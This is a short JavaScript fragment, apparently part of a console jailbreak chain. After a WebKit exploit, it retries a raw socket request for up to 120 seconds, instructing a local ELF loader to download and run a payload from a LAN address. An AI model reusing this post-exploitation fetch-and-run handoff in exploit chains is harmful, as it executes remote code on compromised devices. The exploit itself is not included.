// Post-jailbreak handoff (LNK Loader v1.2): after the FontRanges WebKit
// exploit the JS heap is corrupted — no DOM operations allowed (no logger,
// no fetch, no load_script). Use native BSD socket syscalls only.
const PLDMGR_URI = 'http://192.168.178.59:8000/pldmgr-ng_v0.7.8.elf';

async function post_jailbreak_handoff() {
  const handoffPath = '/?uri=' + encodeURIComponent(PLDMGR_URI) + '&t=' + Date.now();
  const httpRequest = 'GET ' + handoffPath + ' HTTP/1.0\r\nHost: 127.0.0.1:9021\r\nConnection: close\r\n\r\n';

  let success = false;
  for (let attempt = 0; attempt < 120 && !success; attempt++) {
    await new Promise((resolve) => setTimeout(resolve, 1000));
    try {
      send_network('127.0.0.1', 9021, SOCK_STREAM, httpRequest);
      success = true;
    } catch (e) {}
  }

  if (!success) throw new Error('elfldr handoff failed: not reachable after 120s');
}
